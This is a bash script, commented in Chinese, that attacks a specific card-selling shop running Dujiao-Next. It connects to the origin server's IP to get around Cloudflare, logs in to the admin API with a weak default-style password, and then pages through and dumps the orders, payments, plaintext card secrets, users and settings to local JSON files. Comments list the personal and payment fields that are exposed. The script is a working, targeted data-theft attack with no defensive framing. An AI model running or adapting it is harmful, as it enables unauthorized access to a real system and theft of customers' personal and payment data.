#!/bin/bash
# Dujiao-Next 超管弱口令全库导出
# 1. 源站直连绕 CF：curl --resolve faka.005077.xyz:443:173.249.200.229
# 2. 登录拿 24h JWT
curl -s --resolve faka.005077.xyz:443:173.249.200.229 -X POST \
  https://faka.005077.xyz/api/v1/admin/login -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"admin666"}'   # data.token
# 3. 分页拉表（page_size=200；products 硬上限 50）
for p in orders payments card-secrets products categories payment-channels users settings; do
  curl -s --resolve faka.005077.xyz:443:173.249.200.229 \
    "https://faka.005077.xyz/api/v1/admin/$p?page=1&page_size=200" \
    -H "Authorization: Bearer $TOKEN" > $p.json
done
# 表结构：orders 24字段(含 guest_email/client_ip/多级金额) payments 24字段(含 provider_payload 网关原文)
# card-secrets 12字段(secret 明文列) products 35字段